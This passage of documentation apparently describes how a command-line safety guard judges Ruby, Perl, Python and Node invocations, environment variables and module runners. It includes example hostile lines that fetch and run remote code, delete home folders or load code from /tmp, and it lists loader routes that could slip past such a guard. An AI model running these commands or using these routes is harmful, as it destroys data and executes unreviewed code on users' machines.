paths of its `-r`, `-I` and `--require` (a library by name is an installed one;
`-W0`, `--yjit` and the like change nothing loaded), and a value only known when
it runs, or an option of `RUBYOPT` the guard cannot place, is `unknown`;
`RAKEOPT` is rake's options, `unknown` for rake. Also read as loaders, for
every program: `IRBRC`, `PRYRC`, `BUNDLE_USER_PLUGIN`, `RAKE_SYSTEM` and
`JAVACMD` and `RUBY_BUILD_DEFINITIONS` (a file or a folder, judged by where
it is), `SPEC_OPTS` (the libraries of `-r` and `--require`, as any start of
the long name and in a bundle of flags, the folders of `-I` and the files of
`-O` and `--options`, and the spec files it names) and `RUBOCOP_OPTS`, which
rubocop reads as more arguments (read as rubocop's own options are, its
libraries, plugins, `-c` and operands), rake's `TESTOPTS`,
`TESTOPT`, `TEST_OPTS` and `TEST_OPT` (the same, and each word that is no
option, which its test loader requires; rake hands them to `sh`, so a value
with a shell's syntax or a quote, which `Shellwords` would split, is
`unknown`), and the JVM's `JAVA_TOOL_OPTIONS`, `_JAVA_OPTIONS`,
`JDK_JAVA_OPTIONS` and `JAVA_OPTS` (the agents, class path, module path, boot
class path and options file they name, no other option, and `unknown` for a
quote, for a `$`, a backtick or a list or redirect a launcher script may hand
to a shell, for `-XX:OnError=` and `-XX:OnOutOfMemoryError=`, which run a
command, and for what the guard does not read as a path: an `@FILE` of options,
`-agentlib:`, `-Xrun`, a boot class path of another form, `--patch-module` and
`--upgrade-module-path`). rake sets each
`NAME=VALUE` word of its line in its own environment, so those are read as the
line's own are (`rake test TESTOPTS='-r/tmp/evil'`, `rake test
RUBYLIB=/opt/x`, and the ones after a `--` too), `TEST` and `SPEC` name the
files its tasks run (read from its environment too, for `rake` only, and a
value with a shell's syntax is `unknown`), and `-g` (`--system`, not a later
`-G`) loads the rakefiles of `~/.rake`. `rspec` and `rubocop` (and the `ruby`
that runs their binstub) load the libraries of `-r` and `--require`, rubocop's
`--plugin` and `-c` (`--config`, a file that names libraries to load), and
`rspec` the folders of `-I`, the files of `-O` and `--options`, its default path
and patterns (`--default-path`, `-P`, `--pattern`, `--exclude-pattern`, a list
at its commas, a temporary folder no exception) and the spec files it is given,
judged by where they are (`rspec ../x_spec.rb`, and a folder that holds the
workspace is outside it: `rspec ..`, `rubocop ..`). A pattern is read as
`Dir.glob` reads it, wrapped in a group of alternatives by rspec: each brace
group is expanded, nested ones too, and each path it makes is judged
(`spec/{..,y}/../x/*.rb` names `spec/../../x/*.rb`, outside); braces that do not
pair, a backslash (a glob drops it: `spec/.\./x` is `spec/../x`), a value of
more than 4 KB, more than 64 groups or 8 levels of them, and more than 64 paths
are a value only known when it runs, `unknown`; each bound is checked before any
group is expanded (the alternatives are counted before they are made, the paths
that are empty too, which are dropped but still a leaf), and the steps of the
expansion are capped (512), so the work of one value is bounded by them, not by
the length of the line nor by what the groups hold. The options a line sets
(`SPEC_OPTS`, `RUBOCOP_OPTS`, rake's `TESTOPTS`) are in the environment of every
command after them, so what a value loads is worked out once, not for each
command (the last 32 values are kept), and the paths of its patterns count
among the parts it holds with its words and lists (a brace group's alternatives add and its groups multiply, and so does a list at its commas outside the groups: `-P a,b,c` is 3, `-P a{b,c},d{e,f},g` is 5): past 16 parts in one value
or 32 in all the values held, the line's loaders are `unknown` for every
program (`SPEC_OPTS='-P spec/{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}'`, 64 paths, is), so
each command judges at most 32 paths, not as many as the line has commands times
the paths of a value (a value of 64 paths of 400 bytes, then commands to the
length limit, took 1.8 s with the pattern expanded at each command, 5 s with
groups of one alternative besides, and 0.2 s with no pattern; four values of a
list of 64 paths at its commas took 1.4 s when such a list counted none). `rubocop` reads the
configuration of the folder of each file it inspects, so its operands (and
`--stdin` and `--list-enabled-cops-for`) are judged by where they are as spec
files are, and its `-c` as a file that names libraries. The options that take
the next word are the ones the parsers list (rspec's `option_parser.rb`,
rubocop's `options.rb`), `-w` and `--warnings` of rspec not among them. A word
of rake's `TESTOPTS` or of `SPEC_OPTS` that names a file, and rubocop's `-c`,
is a path judged by where it is, whatever its spelling (`test/../../x.rb`
leaves the workspace), not as a library, which a name with no `/` is not
judged for (a library name whose `..` leaves the folder it is looked up in is a
path, judged as it is spelled: `-r x/../../../../tmp/evil` leaves the
workspace); `rails new --rc FILE` reads options from FILE; `gem install
PATH.gem` builds the extensions of the gem it unpacks; `rbenv install PATH` and
`ruby-build PATH FOLDER` run a definition (the first word that is no option)
that is a script; `rvm in DIR do CMD` reads the `.rvmrc` of DIR, and runs CMD
there; and `asdf plugin update` pulls and runs a plugin as `plugin add` does.
The editor of `bundle open` (`BUNDLER_EDITOR`, `VISUAL`, `EDITOR`), `gem open`
(`-e`, `GEM_EDITOR`, `VISUAL`, `EDITOR`) and `rails credentials:edit` and
`encrypted:edit` is a command line, judged as any command. `rvm-shell`'s `-c`
may stand in a bundle of flags (`-lc`) and without one it reads its commands
from its input; `rvm-exec`
takes a version or none, so each reading is judged; `chruby-exec VERSION --
CMD` hands the words after the `--` to a shell as one line, after `chruby
VERSION &&` (a word before the `--` of more than a version's characters is a
script the line does not show, `unknown`); `rvm VERSION rake`,
`gem` and `irb` run as `rvm VERSION ruby` does; and `nocorrect NAME=v cmd`
gives `cmd` the assignment, as `time` does. The loaders a line sets in a loop,
after a `trap` or a function whose body runs a command, or in a `DEBUG`,
`ERR` or `RETURN` trap are also those of the commands the loop, the trap or the
call runs before it, and `LOCATION` too in a command that runs `app:template`
or calls a function when the line runs it. A variable the commands a loop or a
trap runs read is given them for each distinct value, up to a count, past which
(or for a value of more parts than are read) they are given a value only known
when it runs, named after the class of names that overflowed (a lower case
`rubyopt` is read only where Windows reads names in any case, so `for i in 1 2;
do ruby a.rb; export rubyopt='-W0 …'; done` is `safe` on a POSIX machine), so
the work is that of the commands. Not read: the editor of `bundle open` set
later in a loop, a trap or a function (only a line that sets it before reads
it), and a Rakefile or a Gemfile the folders above the workspace hold.
`BUNDLE_GEMFILE` is the
project's folder, judged as `--gemfile` is, for those tools too, and so is
`RUBYGEMS_GEMDEPS` (`-` is the folder Ruby runs in). A Ruby that requires
`bundler` (`-rbundler/setup`, any case, the name's `.` and `..` resolved as
Ruby expands a path, also by `--require` and `RUBYOPT`) sets up the project
of the folder it runs in once every `-C` and `-X` has moved it, each of which
moves from where the one before landed, and a relative library, load path,
script or `Gemfile` is from there. A line that gives more libraries than load
paths and lookups than are placed one by one is `unknown` for them. `ruby -r
PATH`, `-I PATH` and the same of `irb`, `erb` and `pry` load the file at a
path (`~`, a drive, a share and `.\` count) outside the workspace, a temporary
folder too, code the guard does not read: `unknown`. `ruby -S NAME …` runs
`NAME` from `PATH` with the rest: it is judged as that program. `bundle exec
WORD`, with one word that holds white space or a shell's characters, is no
program bundler finds and it hands the word to the system's shell: judged as
a line of it. A subcommand of `bundle`, `rbenv`, `gem`, `asdf` or `rvm` only
known when it runs is `unknown`. `rails` hands what is not its own command to
rake, which reads its options as above, `-e` and `-f` too; rake's `-f`, `-C`,
`-R` and `-I` (and their long names) are judged by where the file or folder is.
Rails' own commands in a namespace (`credentials:edit`, `encrypted:show`,
`db:system:change`) are not rake's. A command of `bundle` or `gem` written by
the start of its name that only it has is that command (`bundle conf set`,
`gem inst -g`); a start that is no command's or more than one's is `unknown`.
Ruby's `-W`, `-0`, `-T` and `-K` take their level, digits or character, and
the switches after them in the word are read (`-We CODE` is `-W -e`);
`ruby -S` is the program it names only when ruby's other options load nothing
and move nowhere (`-r`, `-I`, `-C`, `-X`, `-x`, `-i`), and `RUBYPATH` is a
variable that loads. `-I` takes a list of folders (`:`, `;` on Windows). A
file, folder or library given as a word only known when it runs is `unknown`.
`bundle console` reads its input as `irb` does. `ruby -S NAME` is a program of
`PATH` only when `NAME` is a plain word: a name with a `/` or a `\`, a drive or
`-` is the file it names (`-S ~/x.rb`, `-S /dev/stdin`), judged as `ruby PATH`
is. `ruby -C`, `-X` and `-x` move to a folder judged by where it is. In a
line for a Windows machine, a POSIX shell's too, a list of folders is split at
`;`. `gem install -g FILE` and `gem update -g FILE` are read as OptionParser
reads them (`-Ng FILE`, `-gFILE`, `--fil FILE`), and `gem build` evaluates
the gemspec of `-C DIR` or of the folder. Rails' commands of its own in a
namespace are the ones it has (`credentials:edit`, `encrypted:show`,
`db:system:change`), not any word that starts as they do.
`rails new -m` and `LOCATION=` of `app:template` and `rails:template` are
downloads when a URL, code not read otherwise. `gem install -g FILE` and `gem
build FILE.gemspec` evaluate the file: a project file at that path. `asdf env
PLUGIN CMD`, `rvm-exec`, `rvm-shell -c`, `rvm-auto-ruby` and `rvm VERSION ruby`
run Ruby or its commands, and `asdf plugin add` downloads a plugin.
`bundle config`, written (`set`, `unset`, `--delete`, `KEY VALUE`) without
`--local`, writes the settings every bundle of the user reads, and `bundle plugin
install` downloads and runs a plugin: `unknown`; `bundle init --gemspec FILE` evaluates the
gemspec, so it is judged as a project file at that path.

## Perl

**Perl.** `perl -e CODE` and `perl -E CODE` are read the same way, for the
program named `perl` alone (`perl5`, `perl-rename` and `prename` are not
read as Perl): the options are read up to the script or the code's own
arguments (a word that is no option, `-` or `--`); `-e` and `-E` also in a
bundle (`-le`, `-lne`) or with the code attached (`-eCODE`: the rest of the word
is the code), and several, which perl joins with a line's end into one
script (a line's end ends no statement, so `-e 'print 1' -e 'unlink "x"'` does
not parse, and `-e 'print 1;' -e 'unlink "x"'` is read as one); `-w`, `-W`,
`-X`, `-f`, `-a`, `-l` and `-0` with their octal or hex digits pass. `-n` and
`-p` pass too, but perl wraps the code in `while (<>) { … }`, and `<>` opens
each operand as `open` does with two arguments (an operand that ends in `|`
runs a program), so such a line is read for what its code does and is never
safe. `-i` is read as before (`perl_edits` judges `perl -pi -e 's/a/b/'` as
an edit, and any other `-i` line is `unknown`), as are `-M`, `-m`, `-I`,
`-x`, `-S`, `-s`, `-d`, `-D`, `-C`, `-F`, `-T`, `-t`, `-u`, `-U`, `-c`, `-v`,
`-V`, the long options and any other: they load other code, find it
elsewhere, read it in another encoding or do not run it, so the line is not
read: `unknown`. Its input (a here-document, a here-string, `perl -`) is read
as code too, but after one of those options (`perl -I lib <<'PL'`) it is not
read, as before. Read whole only as `perl -e CODE` (or `-E`) alone, with
nothing but plain words that are no option after it (they only fill `@ARGV`,
which understood code never reads): no other option, no assignment in front of
it, no runner, and code Perl is understood in (a small subset, see
[Code](../code.md#the-strict-subset)). Perls before 5.26 have `.` in `@INC`, and
`-E` and `use` look there for `feature.pm` and the like, so the code is read
whole only in the workspace's folder, as `ruby` is (`cd /tmp && perl -e
'print 1'` is `unknown`). `PERL5OPT` and `PERL5DB`, set on the line or
exported, make any `perl` the line starts load a module or run code first: a
non-empty value is `unknown`, "loads Perl code the guard does not read";
`PERL5LIB` and `PERLLIB` name folders it looks in, judged by where they are
as `RUBYLIB` is (`PERL5LIB=lib perl x.pl` is safe, `PERL5LIB=/tmp/x perl x.pl`
is `unknown`, "loads Perl code from outside the workspace").

## Where the script is

**Where the script is.** Each interpreter's options are read with its own
table of the options that take a value, so the word after one is its value
and never the script: python's `-W`, `-X`, `-Q` and
`--check-hash-based-pycs`; perl's `-I`, `-M`, `-m` (and `-i`, `-0`, `-l`,
`-x`, `-d`, `-D`, `-C`, `-F`, `-V`, which take only the rest of their own
word); ruby's `-I`, `-r`, `-C`, `-E`, `-K` and `--enable`, `--disable`,
`--encoding`, `--external-encoding`, `--internal-encoding`, `--dump`,
`--backtrace-limit`, `--crash-report`, `--parser`; php's `-c`, `-d`, `-z`,
`-t`, `-B`, `-E`, `-S` and their long names, with `-f FILE` and `--file FILE`
the script; lua's `-l`; node's (and `tsx`'s and `ts-node`'s) `-r`, `-C` and
the long options its documentation lists with a value (`--require`,
`--import`, `--loader`, `--title`, `--env-file` and the rest), and
`ts-node`'s `-P`, `-O`, `-C`, `-I`, `-D`. So `perl -I lib <<'PL'` and `ruby -r
json <<'RB'` have no script: they read their code from the here-document, and
are `unknown`; `python3 -W ignore <<'PY'` and `node -r dotenv/config <<'JS'`
have theirs read. Node hands any option it does not know to V8, whose options
with a value take the next word too, so a long option the table does not
know, with no `=`, right before the script makes that word maybe its value:
with an input handed to node (`node --max-old-space-size 4096 <<'JS'`), node
may read its code from there, and the line is `unknown`. A word after `--` is
the script, whatever it starts with (`python3 -- --version` runs a file of
that name). A script only known when it runs (`python3 $F`, `python3 "$F"`,
`node $(…)`, `python3 <(cat x.py)`, `deno run $F`, `bun $F`, `python %F%`)
is `unknown`, `runs a script only known when it runs`, in every shell, and a
process substitution whose commands download (`python3 <(curl -s …)`, also
through a pipeline, `<(curl … | gunzip)`, and for a shell: `bash <(curl …)`,
`source <(wget -qO- …)`) is `run_downloaded`, and so is one an
interpreter or a shell reads from its input (`python3 < <(curl -s …)`,
`bash < <(curl …)`). What `xargs` hands on is the
files a listing names, and stays a script of the workspace's
(`… | xargs python3`). The words after the script are its own arguments.
For CPython (`python`, `python3`, `py`) they are not read for inline code
either, after the script or after the module of `-m`: `python3 -m zipfile
-c a.zip src` makes an archive, and `python3 x.py -c 'import os'` hands
`x.py` its `-c`. CPython's table names every option that takes a value, and
CPython refuses one it does not know, so the script is where it says. The
other Pythons have every word read as before: IPython reads its own options
after the file, where `-c` runs code (`ipython x.py -c …`), and PyPy has
long options that take a value the table does not know (`pypy3 --jit off
-c …`).

## Modules that run what they are given

**Modules that run what they are given.** `python -m MODULE` runs the module
in place of a script, judged as a script is (`python3 -m pytest` is safe),
but `timeit` runs the code it is given, `cProfile`, `profile` and `trace` run
a script under them, and `pdb` and `code` read what to run from the input:
the REPLs `asyncio`, `IPython`, `bpython` and `ptpython` read it from the
input as `code` does, and so does `xonsh`, the shell `xonsh` is, which runs
its `-c` code too (`python3 -m xonsh -c 'rm -rf ~'`): these are `unknown`, `runs code the guard does not
read`, also attached (`-mtimeit`) and after other options. IPython's own
options are its own table: it reads any `--Class.trait=value` as a setting,
and some of those run code before the script
(`--InteractiveShellApp.code_to_run`, `exec_lines`, `exec_files`, the
extensions `--ext` loads), so a long option it has that the guard does not know as harmless (`--no-banner`,
`--profile NAME` and the rest) makes `ipython x.py` `unknown` too. A module only known when it runs is
`unknown`. `-m zipfile -e` and `-m tarfile -e` unpack (see
[Unpacking archives](archives.md#unpacking-archives)).

**Modules loaded before the program.** `NODE_OPTIONS` that load a module
(`--require`, `-r`, `--import`, `--loader`, `--experimental-loader`, also
with `=` or `_` for `-`) have every node the program starts load it first,
code the line does not show (a `data:` URL included): in front of any program
but a builtin that starts nothing (`echo`, `cd`, `export` and the others of
`STARTS_NOTHING`) the line is `unknown`, `loads code through NODE_OPTIONS
that the guard does not read`, wherever the value is set: a prefix
assignment, `env`, an `export` or an assignment earlier in the line
(`NODE_OPTIONS+=` adds to the value the line gave it), PowerShell's
`$env:NODE_OPTIONS = …` (`Set-Item env:NODE_OPTIONS`,
`[Environment]::SetEnvironmentVariable`) and cmd's `set NODE_OPTIONS=…`. The
value is split as node's `ParseNodeOptionsEnvVar` splits it: at a space
outside double quotes, a `"` turning quoting on and off, and inside quotes a
backslash taking the next character as it is (`"--requ\ire"` is
`--require`); a value node cannot split (a backslash at its end inside
quotes, a quote left open) may hold anything. A value only known when it
runs may load one. An `unset NODE_OPTIONS` is not read: it may not run, and
the line stays `unknown`. `NODE_OPTIONS=--max-old-space-size=4096
npm test` loads nothing and stays safe. A module node is told to load on its
own line (`node -r ./setup.js main.js`) is the workspace's code as the script
is, unless the line writes it (see
[Reading more than one unit at a time](several-units.md#reading-more-than-one-unit-at-a-time)).
Neither is code from a pipe or another redirect (`cat x.py | python3`,
`python3 < x.py`), which stays `unknown`, or `run_downloaded` after a download.
Code that PowerShell or cmd hands to an interpreter stays `unknown`: its paths
and commands are not POSIX ones. An interpreter given only a flag that prints
and exits (`--version`, `-V`, `--help`, `-h`) reads no input.

## What the reader itself leaves unknown

**What the reader itself leaves `unknown`.** Code that does not parse; `eval`,
`exec`, `compile`, `Function` and `vm.*` of anything but a literal string (a
literal is read as code of its language, at any depth, to the same limits as
nested scripts); a library call that runs the code it is given or loads code
(`timeit`, `cProfile.run`, `pickle`, `pdb`, `importlib`); `__import__`,
`getattr`, `import()` and `require` of a computed name; an assignment to a
member of a module, of a builtin class or of `process`, `Deno` or `Bun`; an
alias of a call it cannot follow (`r = os.remove`, `map(fs.unlinkSync, files)`);
a module handed on as a value; a read of a path not fully known
(`open(sys.argv[1])`); a command line or an argument only known when the code
runs; a `chdir` it cannot place; a call it has no row for that is given a path
(`unknown` with the reason `gives a path to a call the guard does not read`, or
`read_secret` when the path is a key); and code loaded from outside the
workspace: a module from the network (also `run_downloaded`), a file outside it
(an absolute path, a `file:` URL, `../x.js`), a `data:` URL, a `sys.path` entry
outside it, and a `PYTHONPATH` or `NODE_OPTIONS` that loads such code. A key
among them is `read_secret`. A program the code starts with an environment the
code sets is `unknown` with the reason `starts a program with an environment
set in the code`, because the variable may be one the shell side judges. A name
bound by nested code, and a name written with an escape or not in ASCII, is a
name the reader does not follow. Code too long or nested too deeply to read is
`unreadable`; inline code longer than the reader's `MAX_LEN` (64 KiB, the same as a
line's limit, so a line holds none; see
[Code: The length limit](../code.md#the-length-limit)) is not read: a line
that long is `unreadable` before its code is looked at. Code the reader
stops on is `unknown`, `runs code the guard does not read`. A string worked out from names is cut at 4 KB, and the strings
noted for all names together and the paths read out of them are bounded, so a
few hundred bytes cannot take seconds: a name that went over a limit is dropped,
not read as any string, and a read of it is `unknown`, so no limit makes a line
safe. Every reading of the line's inline code, and of the code that code
runs inside it (read again for each `Code` act, and to see whether it moves
the code's folder), draws from one `Budget` of the reader's, made for the
line's length at the first reading and counted without a clock (see
[Code: Limits](../code.md#limits)), so nesting does not multiply the work: code
nested in four `eval`s costs what the line's length allows, and so does code
given in many pieces, each read whole within the bounds of its one parse: the
budget adds up what each piece's parse cost where no count of that parse sees
it.
Each question asked of the same piece is answered from the one tree the
budget keeps for it. Past it the reading is stopped and the code is not
read, whatever it is given with (`-c`, `-e`, its input, a here-document),
and so is every piece of the line read
after it: `unknown`, `runs code the guard does not read`, and the effect is
unknown, with what the line does beside it kept. JavaScript the grammar reads
two ways at once, code nested past the depth the reader walks, a lexer that
goes over the same text again and again are stopped so, and a chain of
thousands of calls, found too deep to read, is `unknown` the same way. Inline code with a
syntax error is not read through it either (the reader stops where the
grammar starts to recover from the error, so a recovery that would go round
the same tokens with no end costs some milliseconds): `unknown`, with what
the line does beside it kept, where a delete beside the error was once
found. So is code in syntax newer than the grammars know, which runs:
`python3 -c "lazy import shutil; shutil.rmtree('/home/me')"` (Python 3.15)
is `unknown` alone, a known limit (see [Code: Errors](../code.md#errors)). `tests/inline.rs` holds them, through each way the code is given, the
work of one line's readings, nested from none to four deep, to its budget,
and a line of such pieces to the budget's bounds in all.

